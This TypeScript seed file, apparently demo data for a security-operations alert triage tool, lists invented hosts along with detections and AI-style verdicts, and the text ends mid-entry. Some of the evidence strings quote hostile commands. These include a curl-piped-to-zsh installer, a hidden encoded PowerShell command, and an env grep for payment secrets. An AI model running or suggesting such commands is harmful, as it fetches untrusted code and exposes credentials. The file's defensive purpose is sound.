import type {
  ActionKind,
  AiReasoning,
  AiVerdict,
  AlertDetail,
  AlertStatus,
  EvidenceItem,
  EvidenceKind,
  InvestigationDetail,
  MitreTag,
  Recommendation,
  RiskLevel,
  Severity,
  WazuhAgent,
} from "@sable/shared";

/**
 * Synthetic demo dataset. Every hostname, user, IP and domain here is invented
 * for demonstration. Values are generated relative to "now" so the workspace
 * always looks like a live shift.
 */

interface RecSpec {
  id: string;
  kind: ActionKind;
  title: string;
  description: string;
  target: string;
  risk: RiskLevel;
}

interface AlertSpec {
  id: string;
  minutesAgo: number;
  severity: Severity;
  title: string;
  ruleId: string;
  ruleLevel: number;
  groups: string[];
  agentId: string;
  tactic: string;
  technique: string;
  techniqueId: string;
  verdict: AiVerdict;
  confidence?: number;
  status: AlertStatus;
  caseId?: string;
  assignee?: string | null;
  description?: string;
  summary?: string;
  reasoning?: string[];
  evidence?: EvidenceItem[];
  telemetry?: string;
  telemetryTitle?: string;
  context?: string;
  kind?: EvidenceKind;
  extraRaw?: Record<string, unknown>;
  recs?: RecSpec[];
  noDefaultRecs?: boolean;
}

export interface SeedData {
  agents: WazuhAgent[];
  alerts: AlertDetail[];
  investigations: InvestigationDetail[];
}

const AGENT_ROWS: Array<Omit<WazuhAgent, "lastSeen" | "registeredAt"> & { lastSeenMin: number; registeredDays: number }> = [
  { id: "001", name: "jumphost-01", ip: "10.20.1.5", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["bastion", "prod"], lastSeenMin: 0.2, nodeName: "soc-node-01", registeredDays: 284 },
  { id: "002", name: "web-prod-01", ip: "10.20.4.11", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["web", "prod"], lastSeenMin: 0.4, nodeName: "soc-node-01", registeredDays: 284 },
  { id: "003", name: "web-prod-02", ip: "10.20.4.12", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["web", "prod"], lastSeenMin: 0.3, nodeName: "soc-node-01", registeredDays: 284 },
  { id: "004", name: "db-prod-01", ip: "10.20.8.21", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["database", "prod"], lastSeenMin: 0.5, nodeName: "soc-node-01", registeredDays: 278 },
  { id: "005", name: "fin-laptop-14", ip: "10.40.12.114", os: { name: "Windows", version: "11 Pro 23H2", platform: "windows" }, version: "v4.9.2", status: "connected", groups: ["finance", "workstation"], lastSeenMin: 0.6, nodeName: "soc-node-02", registeredDays: 190 },
  { id: "006", name: "hr-laptop-07", ip: "10.40.9.71", os: { name: "Windows", version: "11 Pro 23H2", platform: "windows" }, version: "v4.9.2", status: "connected", groups: ["hr", "workstation"], lastSeenMin: 1.1, nodeName: "soc-node-02", registeredDays: 175 },
  { id: "007", name: "dev-mac-22", ip: "10.30.6.44", os: { name: "macOS", version: "15.1 Sequoia", platform: "darwin" }, version: "v4.9.2", status: "connected", groups: ["engineering", "workstation"], lastSeenMin: 0.8, nodeName: "soc-node-02", registeredDays: 132 },
  { id: "008", name: "k8s-node-03", ip: "10.20.16.33", os: { name: "Amazon Linux", version: "2023", platform: "amzn" }, version: "v4.9.2", status: "connected", groups: ["kubernetes", "prod"], lastSeenMin: 0.4, nodeName: "soc-node-01", registeredDays: 96 },
  { id: "009", name: "k8s-node-04", ip: "10.20.16.34", os: { name: "Amazon Linux", version: "2023", platform: "amzn" }, version: "v4.9.2", status: "connected", groups: ["kubernetes", "prod"], lastSeenMin: 0.7, nodeName: "soc-node-01", registeredDays: 96 },
  { id: "010", name: "app-server-09", ip: "10.20.5.9", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["apps", "prod"], lastSeenMin: 0.5, nodeName: "soc-node-01", registeredDays: 240 },
  { id: "011", name: "dc-01", ip: "10.10.0.10", os: { name: "Windows Server", version: "2022", platform: "windows" }, version: "v4.9.2", status: "connected", groups: ["domain-controller", "identity"], lastSeenMin: 0.3, nodeName: "soc-node-02", registeredDays: 310 },
  { id: "012", name: "legacy-erp-01", ip: "10.20.30.8", os: { name: "Windows Server", version: "2016", platform: "windows" }, version: "v4.7.5", status: "disconnected", groups: ["erp", "legacy"], lastSeenMin: 4380, nodeName: "soc-node-02", registeredDays: 420 },
  { id: "013", name: "cloud-connector", ip: "10.20.2.2", os: { name: "Ubuntu", version: "22.04.5 LTS", platform: "ubuntu" }, version: "v4.9.2", status: "connected", groups: ["cloud", "prod"], lastSeenMin: 0.4, nodeName: "soc-node-01", registeredDays: 210 },
  { id: "014", name: "backup-nas-01", ip: "10.20.40.10", os: { name: "Debian", version: "12 Bookworm", platform: "debian" }, version: "v4.9.2", status: "disconnected", groups: ["backup", "storage"], lastSeenMin: 4862, nodeName: "soc-node-01", registeredDays: 260 },
];

const ALERT_SPECS: AlertSpec[] = [
  {
    id: "ALT-7001",
    minutesAgo: 12,
    severity: "critical",
    title: "Successful SSH login after 47 failed attempts",
    ruleId: "5715",
    ruleLevel: 12,
    groups: ["syslog", "sshd", "authentication_success"],
    agentId: "001",
    tactic: "Credential Access",
    technique: "Brute Force: Password Guessing",
    techniqueId: "T1110.001",
    verdict: "true_positive",
    confidence: 96,
    status: "new",
    caseId: "INV-2041",
    assignee: "Maya Chen",
    description: "sshd accepted a password for svc_deploy from 185.220.101.47 after 47 failures in the preceding six minutes.",
    summary:
      "Almost certainly a compromised service account. After 47 failed SSH attempts, 185.220.101.47 logged in as svc_deploy, escalated to root, installed a systemd persistence unit, and opened an outbound channel to 91.214.124.77. Treat jumphost-01 as compromised.",
    reasoning: [
      "47 failed passwords from one address were followed by a successful password login as svc_deploy four minutes later. That is credential stuffing or brute force, not a user typo.",
      "The session escalated straight to root and wrote a new systemd unit seven minutes later — behavior svc_deploy has never shown on this host.",
      "The new unit opened an outbound TLS session to 91.214.124.77, an address with no prior footprint in this environment.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:47",
        kind: "auth",
        title: "47 failed SSH passwords for svc_deploy",
        detail: "185.220.101.47 → 10.20.1.5:22 · 47 attempts in 6m 12s · usernames tried: svc_deploy, deploy, ubuntu, root",
        indicator: "185.220.101.47",
        source: "sshd · jumphost-01",
      },
      {
        id: "E2",
        timestamp: "AGO:12",
        kind: "auth",
        title: "Password login succeeded from the same source",
        detail: "user svc_deploy · password authentication · session opened from 185.220.101.47",
        indicator: "svc_deploy",
        source: "sshd · jumphost-01",
      },
      {
        id: "E3",
        timestamp: "AGO:8",
        kind: "auth",
        title: "sudo to root from svc_deploy's session",
        detail: "TTY pts/4 · command /bin/bash · no matching change ticket in this window",
        indicator: "pts/4",
        source: "sudo · jumphost-01",
      },
      {
        id: "E4",
        timestamp: "AGO:5",
        kind: "file",
        title: "New systemd persistence unit written",
        detail: "sysupdate.service created · ExecStart=/usr/local/bin/.cache/kworkerd · enabled via systemctl",
        indicator: "/etc/systemd/system/sysupdate.service",
        source: "Syscheck + auditd · jumphost-01",
      },
      {
        id: "E5",
        timestamp: "AGO:3",
        kind: "network",
        title: "Outbound TLS session to an unknown host",
        detail: "kworkerd connected to 91.214.124.77:443 · 2.4 MB sent · destination has no prior footprint in this environment",
        indicator: "91.214.124.77",
        source: "Suricata · jumphost-01",
      },
    ],
    extraRaw: {
      srcip: "185.220.101.47",
      srcport: "51422",
      dstip: "10.20.1.5",
      dstport: "22",
      program: "sshd",
    },
    recs: [
      { id: "rec-7001-1", kind: "block_ip", title: "Block 185.220.101.47", description: "Drop traffic for the source at the perimeter and on jumphost-01.", target: "185.220.101.47", risk: "low" },
      { id: "rec-7001-2", kind: "disable_user", title: "Disable svc_deploy and rotate its credentials", description: "Prevent further logins with the service account while the compromise is scoped.", target: "svc_deploy", risk: "medium" },
      { id: "rec-7001-3", kind: "isolate_host", title: "Isolate jumphost-01 from the network", description: "Cut management access except for the forensic channel. Preserve memory first if possible.", target: "jumphost-01", risk: "high" },
      { id: "rec-7001-4", kind: "collect_forensics", title: "Capture memory and disk from jumphost-01", description: "Preserve kworkerd, the systemd unit, bash history and active sessions for analysis.", target: "jumphost-01", risk: "low" },
    ],
  },
  {
    id: "ALT-7002",
    minutesAgo: 26,
    severity: "high",
    title: "Encoded PowerShell spawned by Outlook",
    ruleId: "100201",
    ruleLevel: 10,
    groups: ["windows", "sysmon", "powershell"],
    agentId: "005",
    tactic: "Execution",
    technique: "Command and Scripting Interpreter: PowerShell",
    techniqueId: "T1059.001",
    verdict: "true_positive",
    confidence: 91,
    status: "new",
    caseId: "INV-2042",
    assignee: "Daniel Okafor",
    description: "outlook.exe spawned powershell.exe with a base64-encoded command and hidden window style on a finance workstation.",
    summary:
      "A malicious document chain is the most likely explanation. Outlook spawned a hidden, encoded PowerShell command that fetched a payload from a newly registered domain, registered a scheduled task, and then tried to read LSASS. Credential Guard blocked the LSASS access, but the host should be treated as compromised.",
    reasoning: [
      "Outlook is not a normal parent process for PowerShell on this fleet; the encoded command and hidden window style match a phishing execution chain.",
      "The payload was fetched from cdn-telemetry.xyz, a domain registered four days ago, and a scheduled task named 'OneDrive Sync Health' was created to relaunch it every 30 minutes.",
      "The chain attempted to read LSASS memory and was blocked by Credential Guard. Earlier LSASS activity on this host suggests the operator had already tested tooling here.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:48",
        kind: "process",
        title: "Outlook spawned PowerShell with an encoded command",
        detail: "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgA… · parent outlook.exe · user e.varga",
        indicator: "powershell.exe",
        source: "Sysmon Event ID 1 · fin-laptop-14",
      },
      {
        id: "E2",
        timestamp: "AGO:44",
        kind: "network",
        title: "Payload retrieved from a newly registered domain",
        detail: "GET cdn-telemetry.xyz/upd.ps1 · 48 KB · domain age 4 days · no prior traffic from this fleet",
        indicator: "cdn-telemetry.xyz",
        source: "Sysmon Event ID 3 · fin-laptop-14",
      },
      {
        id: "E3",
        timestamp: "AGO:41",
        kind: "registry",
        title: "Scheduled task registered for persistence",
        detail: "Task '\\OneDrive Sync Health' → powershell.exe -enc … · runs at logon and every 30 minutes",
        indicator: "\\OneDrive Sync Health",
        source: "Security 4698 · fin-laptop-14",
      },
      {
        id: "E4",
        timestamp: "AGO:33",
        kind: "process",
        title: "LSASS handle request denied",
        detail: "rundll32.exe requested PROCESS_VM_READ on lsass.exe · blocked by Credential Guard",
        indicator: "lsass.exe",
        source: "Sysmon Event ID 10 · fin-laptop-14",
      },
    ],
    extraRaw: {
      parentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
      image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      user: "CORP\\e.varga",
      commandLine: "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA…",
    },
    recs: [
      { id: "rec-7002-1", kind: "kill_process", title: "Terminate the encoded PowerShell process", description: "Stop powershell.exe (PID 8840) and its child rundll32.exe before it can retry.", target: "powershell.exe (PID 8840)", risk: "medium" },
      { id: "rec-7002-2", kind: "block_ip", title: "Block cdn-telemetry.xyz at DNS and egress", description: "Push the domain to DNS filtering and the egress proxy denylist.", target: "cdn-telemetry.xyz", risk: "medium" },
      { id: "rec-7002-3", kind: "isolate_host", title: "Isolate fin-laptop-14 from the network", description: "Contain the workstation while keeping the forensic channel open.", target: "fin-laptop-14", risk: "high" },
      { id: "rec-7002-4", kind: "collect_forensics", title: "Capture memory and PowerShell logs", description: "Preserve the encoded command, scheduled task definition and Outlook message that delivered it.", target: "fin-laptop-14", risk: "low" },
    ],
  },
  {
    id: "ALT-7004",
    minutesAgo: 8,
    severity: "high",
    title: "Sudo to root by svc_deploy from an unusual source",
    ruleId: "5402",
    ruleLevel: 10,
    groups: ["syslog", "sudo"],
    agentId: "001",
    tactic: "Privilege Escalation",
    technique: "Abuse Elevation Control Mechanism: Sudo and Sudo Caching",
    techniqueId: "T1548.003",
    verdict: "true_positive",
    confidence: 89,
    status: "new",
    caseId: "INV-2041",
    assignee: "Maya Chen",
    description: "svc_deploy opened an interactive root shell through sudo on jumphost-01 from a session that originated at 185.220.101.47.",
    summary:
      "This is the privilege-escalation step of the jumphost-01 intrusion. svc_deploy rarely uses interactive sudo from the bastion, and this shell was opened 16 seconds after the suspicious SSH login from 185.220.101.47.",
    telemetryTitle: "Interactive sudo shell opened",
    telemetry: "sudo: svc_deploy : TTY=pts/4 ; PWD=/home/svc_deploy ; USER=root ; COMMAND=/bin/bash · 16 seconds after the SSH login from 185.220.101.47",
    context: "svc_deploy's last interactive sudo on jumphost-01 was 41 days ago and came from the deployment pipeline address, not an external IP.",
    kind: "auth",
    extraRaw: { srcip: "185.220.101.47", user: "svc_deploy", tty: "pts/4", command: "/bin/bash" },
    recs: [
      { id: "rec-7004-1", kind: "disable_user", title: "Disable svc_deploy", description: "Lock the account until its credential rotation is complete.", target: "svc_deploy", risk: "medium" },
      { id: "rec-7004-2", kind: "collect_forensics", title: "Preserve the root shell transcript", description: "Capture auditd records and bash history for pts/4 before the session expires.", target: "jumphost-01", risk: "low" },
    ],
  },
  {
    id: "ALT-7003",
    minutesAgo: 22,
    severity: "high",
    title: "SSH brute force: 47 failed passwords from 185.220.101.47",
    ruleId: "5712",
    ruleLevel: 10,
    groups: ["syslog", "sshd", "authentication_failed"],
    agentId: "001",
    tactic: "Credential Access",
    technique: "Brute Force: Password Guessing",
    techniqueId: "T1110.001",
    verdict: "true_positive",
    confidence: 94,
    status: "investigating",
    caseId: "INV-2041",
    assignee: "Maya Chen",
    description: "47 failed SSH passwords against jumphost-01 from 185.220.101.47 within six minutes, targeting multiple usernames.",
    summary:
      "A focused password-guessing burst against the bastion. The source cycled through four usernames and stopped as soon as svc_deploy authenticated, which makes this the opening move of the broader jumphost-01 incident.",
    telemetryTitle: "Authentication failure burst",
    telemetry: "47 failures in 6m 12s from 185.220.101.47 · usernames tried: svc_deploy (29), deploy (11), ubuntu (4), root (3)",
    context: "185.220.101.47 has not been seen in the last 30 days of Wazuh authentication logs. The address is a known Tor exit node.",
    kind: "auth",
    extraRaw: { srcip: "185.220.101.47", user: "svc_deploy", attempts: 47 },
    noDefaultRecs: true,
    recs: [
      { id: "rec-7003-1", kind: "block_ip", title: "Block 185.220.101.47", description: "Drop the source at the perimeter and on all bastion hosts.", target: "185.220.101.47", risk: "low" },
      { id: "rec-7003-2", kind: "collect_forensics", title: "Export sshd logs for jumphost-01", description: "Preserve the full attempt sequence and source ports for the investigation record.", target: "jumphost-01", risk: "low" },
    ],
  },
  {
    id: "ALT-7005",
    minutesAgo: 47,
    severity: "medium",
    title: "Privileged container started in default namespace",
    ruleId: "100310",
    ruleLevel: 7,
    groups: ["kubernetes", "container_runtime"],
    agentId: "008",
    tactic: "Execution",
    technique: "Deploy Container",
    techniqueId: "T1610",
    verdict: "suspicious",
    confidence: 73,
    status: "new",
    description: "A pod with privileged: true, hostPID and hostPath mounts was scheduled in the default namespace on k8s-node-03.",
    summary:
      "This container breaks the cluster's baseline by running privileged with host namespaces. Confirm whether it belongs to the platform team's node-drain runbook before treating it as hostile.",
    telemetryTitle: "Privileged pod spec observed",
    telemetry: "pod/debug-node-7f9c · image registry.corp.internal/tools/debug:latest · privileged=true · hostPID=true · hostPath /var/lib → /host",
    context: "No privileged pods have run in the default namespace in the previous 14 days; platform-team changes normally land in kube-system with a change ID label.",
    kind: "process",
    extraRaw: { pod: "debug-node-7f9c", namespace: "default", image: "registry.corp.internal/tools/debug:latest" },
  },
  {
    id: "ALT-7006",
    minutesAgo: 95,
    severity: "low",
    title: "File integrity change: /etc/ssh/sshd_config",
    ruleId: "550",
    ruleLevel: 5,
    groups: ["ossec", "syscheck"],
    agentId: "003",
    tactic: "Defense Evasion",
    technique: "Impair Defenses: Disable or Modify System Firewall",
    techniqueId: "T1562.004",
    verdict: "benign",
    confidence: 88,
    status: "resolved",
    assignee: "Maya Chen",
    description: "The sshd_config checksum changed on web-prod-02, matching the configuration management rollout that began at the same minute.",
    summary:
      "Expected configuration drift. The change matches an Ansible rollout on web-prod-02 and was followed by a clean sshd reload with no new listening ports.",
    telemetryTitle: "Checksum change and reload",
    telemetry: "sha256 changed for /etc/ssh/sshd_config · new line: AllowUsers deploy ansible · sshd reloaded by ansible at 10:41:07",
    context: "The Ansible job 'web-hardening-2026-12' was scheduled for this window and targets web-prod-01 and web-prod-02.",
    kind: "file",
  },
  {
    id: "ALT-7007",
    minutesAgo: 140,
    severity: "medium",
    title: "Windows Defender real-time protection disabled",
    ruleId: "62124",
    ruleLevel: 7,
    groups: ["windows", "defender"],
    agentId: "006",
    tactic: "Defense Evasion",
    technique: "Impair Defenses: Disable or Modify Tools",
    techniqueId: "T1562.001",
    verdict: "false_positive",
    confidence: 92,
    status: "dismissed",
    description: "Real-time protection was turned off on hr-laptop-07 by a signed IT remediation script during an onboarding task.",
    summary:
      "Not malicious. The registry change was made by the signed 'IT-Onboard' script, with a matching ticket open and protection re-enabled 14 minutes later.",
    telemetryTitle: "Defender setting changed by management script",
    telemetry: "DisableRealtimeMonitoring set to 1 by IT-Onboard.ps1 · signature valid · re-enabled 14 minutes later by the same script",
    context: "Ticket IT-4821 authorizes a temporary Defender pause for a printer driver install on hr-laptop-07.",
    kind: "registry",
  },
  {
    id: "ALT-7008",
    minutesAgo: 185,
    severity: "high",
    title: "Kerberos TGS burst with RC4 encryption",
    ruleId: "100412",
    ruleLevel: 10,
    groups: ["windows", "security", "kerberos"],
    agentId: "004",
    tactic: "Credential Access",
    technique: "Steal or Forge Kerberos Tickets: Kerberoasting",
    techniqueId: "T1558.003",
    verdict: "suspicious",
    confidence: 76,
    status: "new",
    caseId: "INV-2043",
    assignee: null,
    description: "svc_reporting requested 14 TGS tickets for nine SPNs using RC4 encryption from dev-mac-22 in a 90-second window.",
    summary:
      "Looks like Kerberoasting from dev-mac-22, though an authorized identity assessment could produce the same pattern. Fourteen RC4 TGS requests for nine SPNs — six outside svc_reporting's normal tier — is strong evidence of ticket harvesting.",
    reasoning: [
      "svc_reporting normally requests one or two tickets a day for a single SQL SPN. Fourteen RC4-encrypted requests for nine SPNs in 90 seconds is far outside that baseline.",
      "The requested tickets were never presented to the database service, so the account was not actually using them. That is consistent with offline cracking attempts.",
      "The source is dev-mac-22, a developer laptop that has not generated Kerberos service-ticket traffic in 30 days. No identity assessment is on the change calendar.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:382",
        kind: "auth",
        title: "First TGS request for the SQL service SPN",
        detail: "Account svc_reporting requested MSSQLSvc/db-prod-01.corp.internal:1433 · encryption RC4-HMAC (0x17) · source 10.30.6.44",
        indicator: "10.30.6.44",
        source: "Security 4769 · dc-01",
      },
      {
        id: "E2",
        timestamp: "AGO:190",
        kind: "auth",
        title: "14 more TGS requests for nine SPNs",
        detail: "All RC4-HMAC within 90 seconds · six SPNs do not belong to svc_reporting's normal tier",
        indicator: "svc_reporting",
        source: "Security 4769 · dc-01",
      },
      {
        id: "E3",
        timestamp: "AGO:185",
        kind: "auth",
        title: "Tickets were requested but never used",
        detail: "No matching service-ticket presentations logged on db-prod-01 in the following hour",
        indicator: "db-prod-01",
        source: "Correlation · dc-01 + db-prod-01",
      },
      {
        id: "E4",
        timestamp: "AGO:60",
        kind: "rule",
        title: "dev-mac-22 baseline check",
        detail: "First Kerberos service-ticket activity from this device in 30 days; device is not in the identity admin group",
        indicator: "dev-mac-22",
        source: "Sable baseline",
      },
    ],
    recs: [
      { id: "rec-7008-1", kind: "revoke_sessions", title: "Revoke active tickets for svc_reporting", description: "Invalidate the harvested TGS tickets and force re-authentication.", target: "svc_reporting", risk: "low" },
      { id: "rec-7008-2", kind: "rotate_credentials", title: "Reset svc_reporting credentials", description: "Rotate the service account password and move it to a gMSA if possible.", target: "svc_reporting", risk: "medium" },
      { id: "rec-7008-3", kind: "escalate", title: "Escalate to the identity team", description: "Ask the identity team to confirm no assessment is scheduled and review SPN exposure.", target: "Identity team", risk: "low" },
    ],
  },
  {
    id: "ALT-7009",
    minutesAgo: 255,
    severity: "low",
    title: "Web 404 probe burst from a single source",
    ruleId: "31151",
    ruleLevel: 5,
    groups: ["web", "accesslog", "attack"],
    agentId: "002",
    tactic: "Reconnaissance",
    technique: "Active Scanning: Vulnerability Scanning",
    techniqueId: "T1595.002",
    verdict: "false_positive",
    confidence: 95,
    status: "dismissed",
    description: "A single source requested 212 missing paths on web-prod-01 in under a minute, all returning 404.",
    summary:
      "Internet background noise. The requests were generic path probes with no successful responses, and the source is the team's own external scanner.",
    telemetryTitle: "404 burst across common paths",
    telemetry: "212 requests in 48s from 198.51.100.23 · paths: /.env, /wp-login.php, /actuator/health … · all 404 · user-agent: InternalASM/2.1",
    context: "198.51.100.23 is registered to the internal attack-surface-management scanner and no 2xx response was recorded in the window.",
    kind: "network",
  },
  {
    id: "ALT-7010",
    minutesAgo: 340,
    severity: "medium",
    title: "Shell spawned inside application container",
    ruleId: "100318",
    ruleLevel: 7,
    groups: ["kubernetes", "container_runtime"],
    agentId: "009",
    tactic: "Execution",
    technique: "Container Administration Command",
    techniqueId: "T1609",
    verdict: "suspicious",
    confidence: 64,
    status: "new",
    description: "An interactive shell was started inside the checkout-api container on k8s-node-04 by a process outside the normal entrypoint tree.",
    summary:
      "A shell inside checkout-api is worth a look, but this may be a developer debugging session. The container had no suspicious outbound connections and the shell exited after 41 seconds.",
    telemetryTitle: "Shell launched inside container",
    telemetry: "pod/checkout-api-6c9f4 · /bin/sh -c 'env | grep -i stripe' · parent runc · exited after 41 seconds · no outbound connections",
    context: "checkout-api normally runs distroless with no shell. A debugging sidecar was added to this deployment four days ago.",
    kind: "process",
    extraRaw: { pod: "checkout-api-6c9f4", namespace: "payments", container: "checkout-api" },
  },
  {
    id: "ALT-7011",
    minutesAgo: 430,
    severity: "medium",
    title: "USB mass storage device mounted",
    ruleId: "100220",
    ruleLevel: 7,
    groups: ["windows", "sysmon", "removable_media"],
    agentId: "005",
    tactic: "Initial Access",
    technique: "Replication Through Removable Media",
    techniqueId: "T1091",
    verdict: "suspicious",
    confidence: 66,
    status: "new",
    description: "A USB mass storage device (SanDisk Ultra, 57 GB) was mounted on fin-laptop-14 and wrote 312 files in under four minutes.",
    summary:
      "Unapproved removable storage on a finance endpoint warrants follow-up. The device wrote 312 files, mostly Office documents, and no executable launched from it — but policy requires enrolled, encrypted drives only.",
    telemetryTitle: "Removable volume mounted",
    telemetry: "SanDisk Ultra USB 3.0 · serial 4C530001… · mounted as E: · 312 files written (mostly .xlsx/.docx) · autorun not triggered",
    context: "This serial has not been seen on the fleet. Finance policy allows only BitLocker-enrolled drives registered in the asset inventory.",
    kind: "file",
    extraRaw: { device: "SanDisk Ultra USB 3.0", serial: "4C530001…", drive: "E:" },
  },
  {
    id: "ALT-7012",
    minutesAgo: 505,
    severity: "low",
    title: "Vulnerable OpenSSH package: CVE-2024-6387",
    ruleId: "23503",
    ruleLevel: 5,
    groups: ["vulnerability-detector"],
    agentId: "003",
    tactic: "Initial Access",
    technique: "Exploit Public-Facing Application",
    techniqueId: "T1190",
    verdict: "suspicious",
    confidence: 70,
    status: "new",
    description: "The vulnerability detector reports openssh-server 8.9p1 on web-prod-02 as affected by CVE-2024-6387 (regreSSHion).",
    summary:
      "A real exposure that should be patched on the next maintenance window. The package is vulnerable, but there is no evidence of exploitation and sshd is not directly reachable from the internet.",
    telemetryTitle: "Vulnerable package version installed",
    telemetry: "openssh-server 1:8.9p1-3ubuntu0.6 · fixed in 1:8.9p1-3ubuntu0.10 · CVSS 8.1 · no exploit signature fired",
    context: "web-prod-02 is behind the load balancer and only accepts SSH from jumphost-01. No suspicious sshd children were observed.",
    kind: "rule",
  },
  {
    id: "ALT-7013",
    minutesAgo: 605,
    severity: "high",
    title: "AWS root console login without MFA",
    ruleId: "100520",
    ruleLevel: 10,
    groups: ["aws", "cloudtrail", "authentication"],
    agentId: "013",
    tactic: "Initial Access",
    technique: "Valid Accounts: Cloud Accounts",
    techniqueId: "T1078.004",
    verdict: "suspicious",
    confidence: 79,
    status: "new",
    caseId: "INV-2044",
    assignee: "Maya Chen",
    description: "The AWS root user signed in to the console from 45.148.10.82 without an MFA challenge; this address has not been seen before.",
    summary:
      "A root login from a new address with no MFA is a likely account compromise until proven otherwise. No IAM changes followed in the next two hours, so the actor may have been reconnaissance or the session was blocked by a permission boundary, but the credentials should still be rotated.",
    reasoning: [
      "The root user normally signs in from the corporate range with hardware MFA. This session came from 45.148.10.82 with mfaAuthenticated=false.",
      "The user agent is a headless browser string that has never appeared in CloudTrail for this account, and the source ASN is new.",
      "No IAM or logging changes followed, which lowers immediate blast radius but does not explain how root credentials were obtained.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:612",
        kind: "cloud",
        title: "Root user authenticated to the AWS console",
        detail: "Source 45.148.10.82 · region eu-central-1 · no MFA challenge · user agent: Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome",
        indicator: "45.148.10.82",
        source: "CloudTrail ConsoleLogin · account 4xx9-xxxx-xxxx",
      },
      {
        id: "E2",
        timestamp: "AGO:610",
        kind: "cloud",
        title: "ConsoleLogin recorded mfaAuthenticated=false",
        detail: "userIdentity.type=Root · eventID 9f2c… · session created without an MFA factor",
        indicator: "Root",
        source: "CloudTrail · management event",
      },
      {
        id: "E3",
        timestamp: "AGO:598",
        kind: "cloud",
        title: "No IAM or logging changes in the next two hours",
        detail: "No CreateAccessKey, AttachUserPolicy, StopLogging or DeleteTrail calls were recorded from this session",
        indicator: "No changes",
        source: "CloudTrail · management events",
      },
      {
        id: "E4",
        timestamp: "AGO:590",
        kind: "rule",
        title: "Root login baseline comparison",
        detail: "Previous root login was 94 days ago from corporate egress 203.0.113.24 with hardware MFA",
        indicator: "203.0.113.24",
        source: "Sable baseline",
      },
    ],
    recs: [
      { id: "rec-7013-1", kind: "revoke_sessions", title: "Revoke active AWS sessions for root", description: "Invalidate console sessions and rotate the root console password.", target: "AWS root account", risk: "medium" },
      { id: "rec-7013-2", kind: "rotate_credentials", title: "Rotate root access keys and require hardware MFA", description: "Delete any root access keys and confirm the hardware MFA device is still enrolled.", target: "AWS root account", risk: "high" },
      { id: "rec-7013-3", kind: "escalate", title: "Escalate to the cloud platform team", description: "Ask them to confirm the login and review VPC flow logs for 45.148.10.82.", target: "Cloud platform team", risk: "low" },
    ],
  },
  {
    id: "ALT-7014",
    minutesAgo: 730,
    severity: "low",
    title: "Account lockout after repeated bad passwords",
    ruleId: "60114",
    ruleLevel: 5,
    groups: ["windows", "security", "authentication_failed"],
    agentId: "011",
    tactic: "Credential Access",
    technique: "Brute Force: Password Guessing",
    techniqueId: "T1110.001",
    verdict: "true_positive",
    confidence: 84,
    status: "resolved",
    assignee: "Maya Chen",
    description: "User j.whitaker was locked out after 11 failed sign-ins from the HR VPN subnet within three minutes.",
    summary:
      "A real lockout, but almost certainly a user with a stale saved password rather than an attacker. The attempts came from the corporate VPN range and stopped as soon as the account locked.",
    telemetryTitle: "Account lockout on domain controller",
    telemetry: "j.whitaker · 11 bad-password events in 3m · source 10.40.9.71 (hr-laptop-07) over corporate VPN · account locked at 08:41:12",
    context: "No failures for this account in the previous 30 days and the source device is the user's assigned laptop. Helpdesk ticket HD-2291 was opened immediately afterwards.",
    kind: "auth",
  },
  {
    id: "ALT-7015",
    minutesAgo: 885,
    severity: "medium",
    title: "curl piped to shell from an unsigned domain",
    ruleId: "100610",
    ruleLevel: 8,
    groups: ["macos", "process", "network"],
    agentId: "007",
    tactic: "Command and Control",
    technique: "Command and Scripting Interpreter: Unix Shell",
    techniqueId: "T1059.004",
    verdict: "untriaged",
    status: "new",
    caseId: undefined,
    description:
      "Homebrew installed a formula from an unsigned third-party tap. Its post-install script fetched a remote installer with curl and piped it straight to zsh as the logged-in user.",
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:889",
        kind: "process",
        title: "Homebrew post-install ran a remote script",
        detail: "curl -fsSL https://get.tap-devtools.dev/install.sh | zsh · parent: brew install devtools/fastlane-helper · user a.novak",
        indicator: "get.tap-devtools.dev",
        source: "Endpoint Security · dev-mac-22",
      },
      {
        id: "E2",
        timestamp: "AGO:887",
        kind: "network",
        title: "Installer downloaded a second-stage binary",
        detail: "GET get.tap-devtools.dev/bin/devcached → ~/Library/Application Support/devcache/devcached · 3.1 MB · ad-hoc signed",
        indicator: "devcached",
        source: "Zeek DNS/HTTP · dev-mac-22",
      },
      {
        id: "E3",
        timestamp: "AGO:885",
        kind: "process",
        title: "Launch agent created for persistence",
        detail: "~/Library/LaunchAgents/dev.tap-devtools.cache.plist written · RunAtLoad=true · binary not notarized",
        indicator: "dev.tap-devtools.cache",
        source: "FIM · dev-mac-22",
      },
    ],
    extraRaw: {
      command: "curl -fsSL https://get.tap-devtools.dev/install.sh | zsh",
      tap: "devtools/fastlane-helper",
      user: "a.novak",
      binary: "devcached",
    },
  },
  {
    id: "ALT-7017",
    minutesAgo: 1145,
    severity: "medium",
    title: "Database dump written to /tmp by postgres",
    ruleId: "100410",
    ruleLevel: 8,
    groups: ["linux", "auditd", "database"],
    agentId: "004",
    tactic: "Collection",
    technique: "Data from Local System",
    techniqueId: "T1005",
    verdict: "suspicious",
    confidence: 72,
    status: "new",
    description: "The postgres OS account wrote a 1.8 GB file to /tmp/analytics_export.sql using COPY … TO PROGRAM.",
    summary:
      "A large database export to a world-readable temp path is risky, especially with postgres running COPY TO PROGRAM. Confirm whether the analytics team scheduled it; if not, this could be staging before exfiltration.",
    telemetryTitle: "COPY TO PROGRAM wrote a dump to /tmp",
